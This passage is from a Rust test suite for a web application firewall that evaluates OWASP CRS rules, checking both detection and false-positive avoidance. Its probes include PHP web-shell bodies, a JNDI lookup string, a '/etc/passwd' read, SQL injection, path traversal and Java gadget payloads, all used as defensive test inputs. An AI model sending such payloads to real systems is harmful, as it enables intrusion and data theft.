    /// `rules/advanced/README.md` is only worth reading if it is still true.
    #[test]
    fn advanced_rules_block_ordinary_internal_load_balancer_traffic() {
        let dir = Path::new(env!("CARGO_MANIFEST_DIR")).join("../../rules/advanced");
        let checker = OWASPCheck::from_directory(&dir).with_config(&OwaspConfig::default());

        for forwarded in ["203.0.113.9, 10.0.1.7", "198.51.100.4, 192.168.1.20", "127.0.0.1"] {
            let ctx = probe("GET", "/", "", &[("x-forwarded-for", forwarded)], "", 1);
            let hit = checker.check(&ctx);
            assert!(
                hit.is_some(),
                "rules/advanced/ no longer blocks `X-Forwarded-For: {forwarded}` — if the SSRF \
                 rules were narrowed off the header surface, re-run the audit in rules/README.md \
                 and update the verdict before enabling the directory"
            );
        }

        // The same request without the proxy header is fine, so the header is
        // the whole cause.
        let clean = probe("GET", "/", "", &[], "", 1);
        assert!(checker.check(&clean).is_none(), "the bare request is not the problem");
    }

    /// `action: log` blocks nothing *and is written to the audit log*.
    ///
    /// Both halves are load-bearing and they used to disagree: the `Log` arm of
    /// [`Self::evaluate_rules`] produced a `debug!` and no [`Contribution`], and
    /// [`Self::record_audit`] builds the audit rows from the contributions, so a
    /// matching `log` rule left no audit-log row, no `security_events` row and —
    /// at the default log level — nothing observable at all.
    ///
    /// That made "start with `action: log`, monitor before blocking", which is
    /// what `rules/README.md` tells rule authors and what an operator means by
    /// downgrading a noisy rule to [`RuleState::LogOnly`], an instruction to
    /// watch silence. The `Log` arm now records a `score 0` contribution, which
    /// reaches the audit log and nothing else: no anomaly score, no verdict, no
    /// block. That distinction is the whole difference between `log` and
    /// `block` and is asserted here in both directions.
    #[test]
    fn log_action_is_recorded_in_the_audit_log_and_never_scores() {
        let ctx = probe("GET", "/anything", "", &[], "", 1);

        let (logging, mut worker) = audited(&PROBE_RULE.replace("ACTION", "log"));
        assert_eq!(logging.rule_count(), 1, "the log rule is loaded and enforced");
        assert!(
            logging.check(&ctx).is_none(),
            "a `critical` rule with action=log must not block — it contributes no score"
        );
        let recorded = worker.drain_to_string();
        assert!(
            recorded.contains("[ref \"PROBE-001\"]"),
            "an action=log match must reach the audit log — that is what makes it an observation \
             mode rather than silence: {recorded}"
        );
        assert!(
            recorded.contains("[score \"0\"]"),
            "a log-only match contributes nothing: {recorded}"
        );
        assert!(
            !recorded.contains("[id \"949110\"]"),
            "nothing was blocked, so no blocking-evaluation line: {recorded}"
        );

        // The identical rule with `action: block` does reach the threshold, so
        // the rule and the request are not the reason nothing happened.
        let blocking =
            OWASPCheck::from_yaml(&PROBE_RULE.replace("ACTION", "block")).with_config(&OwaspConfig::default());
        assert!(
            blocking.check(&ctx).is_some(),
            "the same rule with action=block blocks, so `log` is what silenced it"
        );
    }

    /// `rules/modsecurity/response-checks.yaml` describes response bodies.  It
    /// is not on the load path today, but if it ever is, none of it may run
    /// against a request: MODSEC-RESP-006 alone would block every form POST
    /// carrying an `api_key=` parameter.
    ///
    /// Since the response phase was wired these rules *compile* — what must
    /// stay true is that they compile into the response pipeline and nothing
    /// puts them in front of a request. That is a stronger property than the
    /// rejection this used to assert, and the request probes below are what
    /// actually prove it.
    #[test]
    fn shipped_response_checks_are_inert_and_response_phase() {
        let path = Path::new(env!("CARGO_MANIFEST_DIR")).join("../../rules/modsecurity/response-checks.yaml");
        let checker = OWASPCheck::from_file(&path);
        let summary = checker.load_summary();

        assert_eq!(summary.attempted, 12, "declared response-phase rules");
        assert_eq!(summary.compiled, 12, "every one of them is evaluable now");
        assert_eq!(
            checker.request_rule_count(),
            0,
            "no response-phase rule may be enforced on a request"
        );
        assert_eq!(checker.response_rule_count(), 12);

        for (label, ctx) in [
            (
                "form POST carrying an api key",
                probe(
                    "POST",
                    "/settings",
                    "",
                    &[("content-type", "application/x-www-form-urlencoded")],
                    "api_key=abc123&app_key=def456",
                    1,
                ),
            ),
            (
                "git config pasted into a note",
                probe(
                    "POST",
                    "/api/notes",
                    "",
                    &[],
                    "[core]\n\trepositoryformatversion = 0\n",
                    1,
                ),
            ),
            (
                "python traceback in a bug report",
                probe(
                    "POST",
                    "/api/bugs",
                    "",
                    &[],
                    "Traceback (most recent call last):\n  File \"app.py\", line 3",
                    2,
                ),
            ),
        ] {
            assert!(checker.check(&ctx).is_none(), "{label} must not be blocked");
        }
    }

    // ── Surface fields ────────────────────────────────────────────────────────

    #[test]
    fn surface_lists_parse_in_any_order_and_reject_junk() {
        assert_eq!(Field::parse("all"), Some(Field::Multi(Surfaces::ALL)));
        assert_eq!(Field::parse("query+body"), Field::parse("body+query"));
        assert_eq!(
            Field::parse("path+query+body+cookies+headers"),
            Some(Field::Multi(Surfaces::ALL)),
            "the full surface list is exactly `all`"
        );
        // A repeated or unknown surface is a typo, not a narrower rule.
        assert_eq!(Field::parse("query+query"), None);
        assert_eq!(Field::parse("query+banana"), None);
        assert_eq!(Field::parse("query+"), None);
        // A sentinel field is never accepted, whatever variable it names.
        for sentinel in [
            "unmapped_files",
            "unmapped_multipart_part_headers",
            "unmapped_count_request_headers_range",
            "unmapped_chained_capture_equality",
            "unmapped_chained_tx_variable",
        ] {
            assert_eq!(Field::parse(sentinel), None, "{sentinel} must stay unevaluable");
        }
        assert_eq!(Field::parse("count_header_range"), Some(Field::HeaderCount("range")));
        assert_eq!(
            Field::parse("cookie:$Version"),
            Some(Field::CookieNamed("$Version".into()))
        );
        assert_eq!(Field::parse("args_off_domain_url"), Some(Field::ArgsOffDomainUrl));
    }

    #[test]
    fn crs_921230_921250_931130_compile_and_distinguish_positive_and_negative() {
        let dir = Path::new(env!("CARGO_MANIFEST_DIR")).join("../../rules/owasp-crs");
        let checker = OWASPCheck::from_directory(&dir);
        let summary = checker.load_summary();
        assert!(
            summary.rejected.is_empty(),
            "all shipped OWASP CRS rules must compile, rejected: {:?}",
            summary.rejected
        );

        // CRS-921230 (PL3): Range header present vs absent
        let range_pos = probe("GET", "/index", "", &[("range", "bytes=0-10")], "", 3);
        let range_neg = probe("GET", "/index", "", &[("accept", "text/html")], "", 3);
        let pos_921230 = checker.check(&range_pos);
        assert!(
            pos_921230
                .as_ref()
                .is_some_and(|d| d.rule_id.as_deref() == Some("CRS-921230") || d.detail.contains("921230")),
            "CRS-921230 must fire when Range header is present at PL3, got: {pos_921230:?}"
        );
        assert!(
            checker.check(&range_neg).is_none(),
            "CRS-921230 must not fire without Range header"
        );

        // CRS-921250 (PL1): Cookie value equal to '1' ($Version=1) vs normal cookie
        let cookie_pos = probe("GET", "/index", "", &[("cookie", "$Version=1; a=b")], "", 1);
        let cookie_neg = probe("GET", "/index", "", &[("cookie", "session=normalvalue123")], "", 1);
        let pos_921250 = checker.check(&cookie_pos);
        assert!(
            pos_921250
                .as_ref()
                .is_some_and(|d| d.rule_id.as_deref() == Some("CRS-921250") || d.detail.contains("921250")),
            "CRS-921250 must fire on old Cookie V1 ($Version=1), got: {pos_921250:?}"
        );
        assert!(
            checker.check(&cookie_neg).is_none(),
            "CRS-921250 must not false-positive on normal session cookie"
        );

        // CRS-931130 (PL2): Off-domain URL in argument vs same-domain URL
        let rfi_pos = probe(
            "GET",
            "/fetch",
            "next=https://evil.example.net/payload",
            &[("host", "app.example.com")],
            "",
            2,
        );
        let rfi_neg = probe(
            "GET",
            "/fetch",
            "next=https://app.example.com/dashboard",
            &[("host", "app.example.com")],
            "",
            2,
        );
        let pos_931130 = checker.check(&rfi_pos);
        assert!(
            pos_931130
                .as_ref()
                .is_some_and(|d| d.rule_id.as_deref() == Some("CRS-931130") || d.detail.contains("931130")),
            "CRS-931130 must fire on off-domain URL argument at PL2, got: {pos_931130:?}"
        );
        assert!(
            checker.check(&rfi_neg).is_none(),
            "CRS-931130 must not fire on same-domain URL argument"
        );
    }

    #[test]
    fn a_surface_list_scans_only_the_surfaces_it_names() {
        let checker = OWASPCheck::from_yaml(&single_rule_yaml("query+cookies", "contains", "'needle'"));
        assert_eq!(checker.rule_count(), 1);

        assert!(
            checker.check(&probe("GET", "/", "a=needle", &[], "", 1)).is_some(),
            "query"
        );
        assert!(
            checker
                .check(&probe("GET", "/", "", &[("cookie", "x=needle")], "", 1))
                .is_some(),
            "cookies"
        );
        // Surfaces the field does not name must be left alone.
        assert!(
            checker.check(&probe("GET", "/needle", "", &[], "", 1)).is_none(),
            "path"
        );
        assert!(
            checker.check(&probe("POST", "/", "", &[], "needle", 1)).is_none(),
            "body"
        );
        assert!(
            checker
                .check(&probe("GET", "/", "", &[("x-thing", "needle")], "", 1))
                .is_none(),
            "header value"
        );
    }

    #[test]
    fn user_agent_and_referer_surfaces_do_not_leak_into_other_headers() {
        let checker = OWASPCheck::from_yaml(&single_rule_yaml("user_agent+referer", "contains", "'needle'"));
        assert_eq!(checker.rule_count(), 1);

        for header in ["user-agent", "referer"] {
            assert!(
                checker
                    .check(&probe("GET", "/", "", &[(header, "needle")], "", 1))
                    .is_some(),
                "{header} must be scanned"
            );
        }
        for header in ["accept", "x-forwarded-for", "cookie"] {
            assert!(
                checker
                    .check(&probe("GET", "/", "", &[(header, "needle")], "", 1))
                    .is_none(),
                "{header} must not be scanned"
            );
        }
    }

    /// Regression guard for the response-phase mislabelling: these bodies are
    /// ordinary application traffic (bug reports, error-reporting payloads,
    /// CMS content) that the `response-*.yaml` rules used to block outright
    /// because they were tagged `field: body`.
    #[test]
    fn response_phase_patterns_do_not_block_ordinary_request_bodies() {
        let checker = OWASPCheck::from_directory(&crs_dir());

        // Paranoia 1 (the shipped default).
        for body in [
            // php-errors.data phrases — short strings that occur in prose.
            "note=we call SQLBindCol here",
            "report=Got chunk while reading",
            // asp-dotnet-errors.data phrase.
            "msg=Invalid XBM file",
            // web-shells-php.data phrase that is the name of legitimate
            // open-source software.
            "html=<title>Tiny File Manager</title>",
            // A stack trace POSTed to an error-reporting endpoint.
            "err=java.sql.SQLException: connection refused",
            // CRS-950140 `^#!\s?/` — any script or config upload.
            "#!/x",
        ] {
            assert!(
                checker.check(&make_ctx_with_body(body, 1)).is_none(),
                "PL1 must not block ordinary request body: {body}"
            );
        }

        // Paranoia 2 additionally enabled the Ruby and IIS leakage rules.
        for body in ["tpl=hello #{name}", "path=c:/inetpub/logs"] {
            assert!(
                checker.check(&make_ctx_with_body(body, 2)).is_none(),
                "PL2 must not block ordinary request body: {body}"
            );
        }

        // CRS-950100 tests RESPONSE_STATUS `^5\d{2}$`; while it carried
        // `field: all` it matched the request's own `Content-Length` header,
        // so every PL2 request with a 500..599-byte body was blocked.
        let mut ctx = make_ctx_with_body("hello", 2);
        ctx.headers.insert("content-length".into(), "512".into());
        assert!(
            checker.check(&ctx).is_none(),
            "a 512-byte request body is not a 5xx response status"
        );
    }

    /// Disabling the response-phase web-shell rules must not lose request-phase
    /// web-shell *upload* detection: the CRS 933 PHP-injection rules already
    /// cover it, and they run against the request's parameters.
    ///
    /// *Parameters*, not "the body": the 933 rules name
    /// `REQUEST_COOKIES|REQUEST_COOKIES_NAMES|ARGS_NAMES|ARGS|XML:/*` upstream
    /// and no `REQUEST_BODY`, so the shell has to arrive somewhere a body
    /// processor turns into a parameter. Both spellings below do — a urlencoded
    /// body with no `=` in it is one `ARGS` member whose *name* is the whole
    /// payload, which is exactly what upstream's URLENCODED processor makes of
    /// it — and that is the surface the rule reads. A body sent with no
    /// `Content-Type` at all populates only `REQUEST_BODY` upstream; here an
    /// untyped text body is also one anonymous `ARGS_POST` member (see
    /// `an_untyped_text_body_is_one_anonymous_parameter`).
    #[test]
    fn php_webshell_upload_is_still_detected_in_the_request_phase() {
        let checker = OWASPCheck::from_directory(&crs_dir());

        for body in [
            "<?php\n$auth_pass=\"\";\necho \"<title>r57 shell</title>\";\n@eval($_POST['cmd']);\n",
            "<?php system($_GET['c']); ?>",
        ] {
            let mut ctx = make_ctx_with_body(body, 1);
            ctx.headers
                .insert("content-type".into(), "application/x-www-form-urlencoded".into());
            let hit = checker
                .check(&ctx)
                .unwrap_or_else(|| panic!("web-shell upload must still be detected: {body}"));
            let id = hit.rule_id.unwrap_or_default();
            assert!(
                !id.starts_with("CRS-955"),
                "detection must come from a request-phase rule, not the 955 response set, got {id}"
            );
        }
    }

    /// An untyped text body is one anonymous `ARGS_POST` member as well as
    /// `REQUEST_BODY`, and the whole-body surface stands aside for the fields
    /// that read both; a sniffed JSON document keeps its own members, a
    /// declared type its own processor, and an untyped non-`POST` body with a
    /// NUL byte (opaque) stays out.
    #[test]
    fn an_untyped_text_body_is_one_anonymous_parameter() {
        let members = |method: &str, headers: &[(&str, &str)], body: &str| {
            let ctx = probe(method, "/api", "", headers, body, 1);
            let view = RequestView::new(&ctx);
            let args: Vec<(String, String)> = view
                .args_post()
                .members
                .iter()
                .map(|arg| (arg.name.clone(), arg.value.clone()))
                .collect();
            (
                args,
                view.body_surface_applies(Surfaces(Surfaces::BODY | Surfaces::ARGS_POST)),
            )
        };
        let (args, blob) = members("GET", &[], "line one\n${jndi:ldap://x/a}");
        assert_eq!(args, [(String::new(), "line one\n${jndi:ldap://x/a}".to_owned())]);
        assert!(!blob, "the member carries the body; the blob stands aside");

        let (args, blob) = members("POST", &[], "a%20b+c");
        assert_eq!(
            args,
            [(String::new(), "a b c".to_owned())],
            "decoded as REQUEST_BODY is"
        );
        assert!(!blob);

        let (args, blob) = members("POST", &[], r#"{"q":"x"}"#);
        assert_eq!(
            args,
            [("q".to_owned(), "x".to_owned())],
            "a sniffed document keeps its members"
        );
        assert!(blob);

        let (args, blob) = members("POST", &[("content-type", "text/plain")], "hello");
        assert!(args.is_empty(), "a declared type keeps its processor");
        assert!(blob);

        let (args, blob) = members("GET", &[], "bin\u{0}ary");
        assert!(args.is_empty(), "an opaque untyped body is not a parameter");
        assert!(blob);

        let (args, _) = members("GET", &[], "");
        assert!(args.is_empty(), "no body, no member");
    }

    /// A representative `pm_from_file` rule from the shipped set actually fires.
    #[test]
    fn shipped_crs_scanner_wordlist_rule_fires() {
        let checker = OWASPCheck::from_directory(&crs_dir());
        // CRS-913100 — scanners-user-agents.data on the User-Agent header.
        let ctx = make_ctx_with_header("user-agent", "sqlmap/1.7#stable (http://sqlmap.org)");
        let hit = checker.check(&ctx);
        assert!(
            hit.is_some(),
            "a known scanner UA must be detected by the shipped rules"
        );
    }
    // ── Chained rules (ModSecurity `chain`) ──────────────────────────────────

    /// Evaluate one shipped rule by id, ignoring the paranoia gate.
    ///
    /// The point of these tests is the rule's own semantics; whether the host
    /// runs at PL1 or PL2 is a separate policy question, and several of the
    /// chained rules are PL2.
    fn fires(checker: &OWASPCheck, id: &str, ctx: &RequestCtx) -> bool {
        checker
            .rules
            .iter()
            .find(|r| r.id == id)
            .unwrap_or_else(|| panic!("{id} must be an enforced rule"))
            .matches(&RequestView::new(ctx))
    }

    /// Ordinary traffic that every chained rule used to block, because only
    /// the rule's *first* condition survived the conversion.
    ///
    /// Each entry names the rule that blocked it and the condition that was
    /// missing.  These are the regressions the `chain:` schema exists to fix.
    #[test]
    fn chained_rules_do_not_block_ordinary_traffic() {
        let checker = OWASPCheck::from_directory(&crs_dir());

        let cases: Vec<(&str, RequestCtx)> = vec![
            // CRS-944110's first condition is `@rx (?:runtime|processbuilder)`.
            // Alone it blocked every request that so much as mentions the word;
            // the chained condition requires the *same* value to also contain
            // `unmarshaller|base64data|java.`.
            (
                "944110: java runtime mentioned in a log payload",
                probe(
                    "POST",
                    "/api/logs",
                    "",
                    &[("content-type", "application/json")],
                    "{\"msg\":\"java runtime version 17.0.9 started\"}",
                    1,
                ),
            ),
            (
                "944110: 'runtime' as a documentation query",
                probe("GET", "/docs", "topic=runtime", &[], "", 1),
            ),
            (
                "944110: ProcessBuilder named in a trace header",
                probe("GET", "/", "", &[("x-trace", "processbuilder")], "", 1),
            ),
            // CRS-944120 is the same shape with the gadget list first.
            (
                "944120: gadget class name in prose without a spawn call",
                probe("POST", "/api/notes", "", &[], "note=InvokerTransformer explained", 1),
            ),
            // CRS-932205/6/7 first conditions match *any* Referer
            // (`^[^#]+`, `#.*`), so a plain product link was a 403.
            (
                "932205/932206: ordinary Referer",
                probe(
                    "GET",
                    "/p",
                    "",
                    &[("referer", "https://shop.example.com/products?page=2")],
                    "",
                    2,
                ),
            ),
            (
                "932207: Referer carrying a fragment",
                probe(
                    "GET",
                    "/p",
                    "",
                    &[("referer", "https://shop.example.com/docs#section-2")],
                    "",
                    2,
                ),
            ),
            (
                "932207: scroll-to-text fragment",
                probe(
                    "GET",
                    "/p",
                    "",
                    &[("referer", "https://shop.example.com/docs#:~:text=hello")],
                    "",
                    2,
                ),
            ),
            // CRS-920200 exempts PDF viewers, which legitimately ask for many
            // ranges; without the chained condition every one was blocked.
            (
                "920200: multi-range PDF fetch",
                probe(
                    "GET",
                    "/docs/manual.pdf",
                    "",
                    &[("range", "bytes=0-1,1-2,2-3,3-4,4-5,5-6,6-7")],
                    "",
                    2,
                ),
            ),
            // CRS-933150 matches PHP function *names*; the chained condition
            // requires a parenthesis, i.e. an actual call.
            (
                "933150: PHP function name in prose",
                probe(
                    "POST",
                    "/api/notes",
                    "",
                    &[],
                    "note=we replaced array_map with a loop",
                    1,
                ),
            ),
            // CRS-932200's first condition matches a quote followed by a path;
            // the chain requires the same value to hold a slash *and*
            // whitespace, i.e. a command line.
            (
                "932200: relative redirect target in a query argument",
                probe("GET", "/login", "next=/account/settings?tab=billing", &[], "", 2),
            ),
            // CRS-943110/943120 only mean "session id in the URL *and* an
            // off-domain / absent Referer".
            (
                "943110: session id parameter with a same-origin Referer",
                probe(
                    "GET",
                    "/x",
                    "phpsessid",
                    &[("referer", "https://example.com/a"), ("host", "example.com")],
                    "",
                    1,
                ),
            ),
            (
                "943120: session id parameter with a Referer present",
                probe(
                    "GET",
                    "/x",
                    "phpsessid",
                    &[("referer", "https://example.com/a"), ("host", "example.com")],
                    "",
                    1,
                ),
            ),
            // CRS-931130 is refused outright (its chain reads a `setvar`
            // collection): its first condition alone blocked every OAuth
            // redirect and every absolute URL in a query argument.
            (
                "931130: absolute URL in an OAuth redirect parameter",
                probe(
                    "GET",
                    "/oauth/authorize",
                    "redirect_uri=https://app.example.com/cb&state=xyz",
                    &[("host", "example.com")],
                    "",
                    2,
                ),
            ),
            // CRS-942130 is refused outright (see the converter's
            // `args_self_equality` note): its capture-equality test reads the
            // query string's own `name=value` separator as a tautology.
            (
                "942130: a parameter whose value equals its name",
                probe("GET", "/s", "tab=tab", &[], "", 2),
            ),
        ];

        for (label, ctx) in &cases {
            assert!(
                checker.check(ctx).is_none(),
                "{label} must not be blocked, got {:?}",
                checker.check(ctx).and_then(|d| d.rule_id)
            );
        }
    }

    /// Whether `rule` (`CRS-944100`) contributed to the verdict on `ctx`.
    fn contributes(checker: &OWASPCheck, ctx: &RequestCtx, rule: &str) -> bool {
        checker
            .check(ctx)
            .is_some_and(|hit| hit.rule_id.as_deref() == Some(rule) || hit.detail.contains(rule))
    }

    /// B04, CRS FTW 944100-11/12/15/16, 944110-11/12/15/16, 944120-6.. and
    /// 944210-6..: a Java class name as an XML element or attribute *name* is
    /// not a value. Upstream reads an XML body through `XML:/*` (text) and
    /// `XML://@*` (attribute values) only and leaves `REQUEST_BODY` empty, so
    /// the whole-body blob no longer reaches the rules that name both.
    #[test]
    fn xml_names_are_not_values_but_xml_values_still_are() {
        let checker = OWASPCheck::from_directory(&crs_dir());
        let xml = |body: &str| probe("POST", "/", "", &[("content-type", "application/xml")], body, 1);
        for benign in [
            "<java.lang.Runtime>foo</java.lang.Runtime>",
            "<xml java.lang.Runtime=\"foo\"/>",
            "<root><java.lang.ProcessBuilder x=\"1\">ok</java.lang.ProcessBuilder></root>",
        ] {
            for rule in ["CRS-944100", "CRS-944110", "CRS-944130"] {
                assert!(
                    !contributes(&checker, &xml(benign), rule),
                    "{rule} fired on the names in {benign}"
                );
            }
        }
        // The same keywords as an element's text or an attribute's value.
        for attack in [
            "<xml>java.lang.Runtime</xml>",
            "<xml attr=\"java.lang.Runtime\"/>",
            "<xml>java.lang.ProcessBuilder</xml>",
        ] {
            assert!(
                contributes(&checker, &xml(attack), "CRS-944100"),
                "CRS-944100 missed {attack}"
            );
        }
        // Not routed to the XML processor: upstream's REQUEST_BODY holds the
        // bytes (CRS-901340 forces it), and so does the blob here.
        let name = "<java.lang.Runtime>foo</java.lang.Runtime>";
        assert!(contributes(
            &checker,
            &probe("POST", "/", "", &[], name, 1),
            "CRS-944100"
        ));
        assert!(contributes(
            &checker,
            &probe("POST", "/", "", &[("content-type", "text/plain")], name, 1),
            "CRS-944100"
        ));
        // A typed body the XML scanner could not read cleanly keeps the blob.
        let entity = "<!DOCTYPE r [<!ENTITY e \"v\">]><java.lang.Runtime>&e;</java.lang.Runtime>";
        assert!(contributes(&checker, &xml(entity), "CRS-944100"));
    }

    /// B04, CRS FTW 941180-7: upstream rule 941010 drops `REQUEST_FILENAME`
    /// from the `xss-perf-disable` rules when the path holds only letters,
    /// digits and `-./_`. Any other byte keeps it a target.
    #[test]
    fn a_plain_path_is_no_target_of_the_xss_keyword_rules() {
        let checker = OWASPCheck::from_directory(&crs_dir());
        let get = |path: &str, query: &str| probe("GET", path, query, &[], "", 1);
        for benign in ["/get/javascript-manual/document.cookie", "/docs/window.location/A-Z_09"] {
            assert!(!contributes(&checker, &get(benign, ""), "CRS-941180"), "{benign}");
        }
        for attack in [
            "/x/document.cookie;",
            "/x/<b>document.cookie",
            "/x/document.cookie%3C",
            "/x/document cookie/document.cookie",
        ] {
            assert!(
                contributes(&checker, &get(attack, ""), "CRS-941180"),
                "CRS-941180 missed {attack}"
            );
        }
        // The parameters are never exempt.
        assert!(contributes(&checker, &get("/x", "q=document.cookie"), "CRS-941180"));
        // `path_xss` is the only spelling that is exempt: the unconditional
        // `path` surface still reads a plain path.
        let plain = |path: &str| RequestView::new(&get(path, "")).path_is_plain();
        assert!(plain("/a/b.c-d_E9"));
        assert!(!plain("/a/b c"));
        assert!(!plain("/a/b:c"));
        assert!(plain("/a/%2e"), "the decoded path is tested");
    }

    /// B04, CRS FTW 921240-1/2 and 930100-3: `REQUEST_URI_RAW` is the whole
    /// request target. CVE-2021-40438's `unix:…|` lives in the query.
    #[test]
    fn request_uri_raw_includes_the_raw_query() {
        let checker = OWASPCheck::from_directory(&crs_dir());
        let get = |query: &str| probe("GET", "/", query, &[], "", 1);
        for attack in [
            "unix:AAAAAAAAA|http://example.com/",
            "unix%3AAAAAAAAAA|http://example.com/",
        ] {
            assert!(
                contributes(&checker, &get(attack), "CRS-921240"),
                "CRS-921240 missed {attack}"
            );
        }
        for benign in ["os=unix&pipe=a|b", "q=unix", "q=a%7Cb"] {
            assert!(!contributes(&checker, &get(benign), "CRS-921240"), "{benign}");
        }
        assert!(contributes(
            &checker,
            &get("foo=0x2e.%000x2f0x2e.%00/WINDOWS/win.ini"),
            "CRS-930100"
        ));
        let query = get("a=%41");
        assert_eq!(RequestView::new(&query).uri_raw, "/?a=%41");
        // No fragment, as the gateway's parser delivers none.
        let fragment = get("lang=en#install");
        assert_eq!(RequestView::new(&fragment).uri_raw, "/?lang=en");
        let bare = make_ctx("GET", "/p", 0);
        assert!(matches!(RequestView::new(&bare).uri_raw, Cow::Borrowed("/p")));
    }

    /// What each chained rule is actually for must still be caught — by that
    /// very rule, not incidentally by a neighbour.
    #[test]
    fn chained_rules_still_detect_their_attacks() {
        let checker = OWASPCheck::from_directory(&crs_dir());

        let cases: Vec<(&str, RequestCtx)> = vec![
            (
                "CRS-944110",
                probe(
                    "POST",
                    "/struts",
                    "",
                    &[("content-type", "application/xml")],
                    "<map><jdk.nashorn.internal.objects.NativeString><value \
                     class=\"com.sun.xml.internal.bind.v2.runtime.unmarshaller.Base64Data\">",
                    1,
                ),
            ),
            // Lower-case on purpose: upstream CRS applies `t:lowercase` to
            // this rule and this engine implements no transformation pipeline,
            // so `InvokerTransformer` as written in a Java class name is not
            // matched.  That gap predates chaining and is tracked separately.
            (
                "CRS-944120",
                probe(
                    "POST",
                    "/api",
                    "",
                    &[("content-type", "application/xml")],
                    "org.apache.commons.collections.functors.invokertransformer runtime",
                    1,
                ),
            ),
            (
                "CRS-932206",
                probe("GET", "/", "", &[("referer", "x';id /tmp'")], "", 2),
            ),
            (
                "CRS-920200",
                probe(
                    "GET",
                    "/img/tile.png",
                    "",
                    &[("range", "bytes=0-1,1-2,2-3,3-4,4-5,5-6,6-7")],
                    "",
                    2,
                ),
            ),
            (
                "CRS-933150",
                probe(
                    "POST",
                    "/api/notes",
                    "",
                    &[("content-type", "application/x-www-form-urlencoded")],
                    "note=array_map('system',$_GET)",
                    1,
                ),
            ),
            (
                "CRS-932200",
                probe(
                    "POST",
                    "/run",
                    "",
                    &[("content-type", "application/x-www-form-urlencoded")],
                    "cmd='/bin/cat /etc/passwd'",
                    2,
                ),
            ),
            ("CRS-942131", probe("GET", "/s", "id=1 or 3>2", &[], "", 2)),
            ("CRS-942521", probe("GET", "/s", "u=admin' or 1", &[], "", 2)),
            (
                "CRS-943110",
                probe(
                    "GET",
                    "/x",
                    "phpsessid",
                    &[("referer", "https://evil.test/a"), ("host", "example.com")],
                    "",
                    1,
                ),
            ),
            (
                "CRS-943120",
                probe("GET", "/x", "phpsessid", &[("host", "example.com")], "", 1),
            ),
        ];

        for (id, ctx) in &cases {
            assert!(fires(&checker, id, ctx), "{id} must still fire on its own attack");

            // Matching and blocking are no longer the same statement. Under the
            // anomaly-score model a lone match blocks only when the rule's
            // severity reaches the threshold by itself. Every rule in this set
            // is `critical` (+5 against a threshold of 5) except CRS-920200,
            // which upstream declares `severity:'WARNING'` (+3) — upstream does
            // not deny on it alone either, it scores it and waits for a second
            // rule. See `evaluate` / `AnomalyScoring::blocks_alone`.
            let expected_block = *id != "CRS-920200";
            assert_eq!(
                checker.check(ctx).is_some(),
                expected_block,
                "{id}: a lone match must block iff its severity reaches the threshold on its own"
            );
        }

        // Pin the reason CRS-920200 is the exception, so a severity change in
        // the rule file cannot quietly turn this into "the engine regressed".
        let range_rule = checker
            .rules
            .iter()
            .find(|r| r.id == "CRS-920200")
            .expect("CRS-920200 must be an enforced rule");
        assert_eq!(range_rule.severity, Severity::Warning);
        assert!(!checker.scoring.blocks_alone(Severity::Warning));
    }

    /// A chain stops at the first condition that fails, and the whole rule is
    /// silent unless every condition holds.
    #[test]
    fn chain_requires_every_condition() {
        let yaml = r#"
version: "1.0"
rules:
  - id: TEST-CHAIN
    name: chained rule
    category: test
    severity: critical
    paranoia: 1
    field: query
    operator: contains
    value: alpha
    chain:
      - field: query
        operator: contains
        value: beta
      - field: header_referer
        operator: contains
        value: gamma
    action: block
"#;
        let checker = OWASPCheck::from_yaml(yaml);
        assert_eq!(checker.rule_count(), 1);

        let all = probe("GET", "/", "alpha+beta", &[("referer", "gamma")], "", 1);
        assert!(checker.check(&all).is_some(), "every condition holds");

        for (label, ctx) in [
            ("head fails", probe("GET", "/", "beta", &[("referer", "gamma")], "", 1)),
            (
                "link 0 fails",
                probe("GET", "/", "alpha", &[("referer", "gamma")], "", 1),
            ),
            ("link 1 fails", probe("GET", "/", "alpha+beta", &[], "", 1)),
        ] {
            assert!(checker.check(&ctx).is_none(), "{label}: chain must not fire");
        }
    }

    /// `matched_value` is the value the previous condition matched, not the
    /// whole request: a second condition satisfied by a *different* surface
    /// must not complete the chain.
    #[test]
    fn matched_value_is_scoped_to_the_value_that_matched() {
        let yaml = r#"
version: "1.0"
rules:
  - id: TEST-MATCHED
    name: matched value chain
    category: test
    severity: critical
    paranoia: 1
    field: query+body
    operator: contains
    value: runtime
    chain:
      - field: matched_value
        operator: contains
        value: java
    action: block
"#;
        let checker = OWASPCheck::from_yaml(yaml);
        assert_eq!(checker.rule_count(), 1);

        let same = probe("POST", "/", "", &[], "java.runtime.exec", 1);
        assert!(checker.check(&same).is_some(), "one value satisfies both conditions");

        // `runtime` in the query, `java` in the body: two different values, so
        // the chain must stay silent.  A naive "re-scan the whole request"
        // implementation would fire here.
        let split = probe("POST", "/", "topic=runtime", &[], "a java tutorial", 1);
        assert!(checker.check(&split).is_none(), "different values must not combine");
    }

    /// `matched_value` carries the *decoded* form when the match was made on
    /// one, mirroring `ModSecurity` `MATCHED_VARS` holding the transformed
    /// value.
    #[test]
    fn matched_value_carries_the_decoded_form() {
        let yaml = r#"
version: "1.0"
rules:
  - id: TEST-DECODED
    name: decoded matched value
    category: test
    severity: critical
    paranoia: 1
    field: query
    operator: contains_any
    value: 'system'
    chain:
      - field: matched_value
        operator: contains
        value: '('
    action: block
"#;
        let checker = OWASPCheck::from_yaml(yaml);
        let ctx = probe("GET", "/", "cmd=%73ystem%28id%29", &[], "", 1);
        assert!(
            checker.check(&ctx).is_some(),
            "the chain must see the urlDecoded text the phrase matched"
        );
    }

    /// `tx:N` reads the capture groups of the last capturing condition, and
    /// `%{TX.N}` expands one on the right-hand side.
    #[test]
    fn captures_are_bound_and_comparable() {
        let yaml = r#"
version: "1.0"
rules:
  - id: TEST-CAPTURE
    name: capture equality
    category: test
    severity: critical
    paranoia: 1
    field: query
    operator: regex
    value: '([a-z]+)=([a-z]+)'
    capture: true
    chain:
      - field: tx:1
        operator: equals
        value: '%{TX.2}'
    action: block
"#;
        let checker = OWASPCheck::from_yaml(yaml);
        assert_eq!(checker.rule_count(), 1);
        assert!(
            checker.check(&probe("GET", "/", "same=same", &[], "", 1)).is_some(),
            "identical captures must fire"
        );
        assert!(
            checker.check(&probe("GET", "/", "left=right", &[], "", 1)).is_none(),
            "different captures must not fire"
        );
    }

    /// `%{REQUEST_HEADERS.HOST}` expands to the request's `Host` header, and a
    /// request without one must not satisfy the *negated* comparison — the
    /// failure mode that would block every `Host`-less request.
    #[test]
    fn host_macro_expands_and_an_absent_host_never_matches() {
        let yaml = r#"
version: "1.0"
rules:
  - id: TEST-HOST
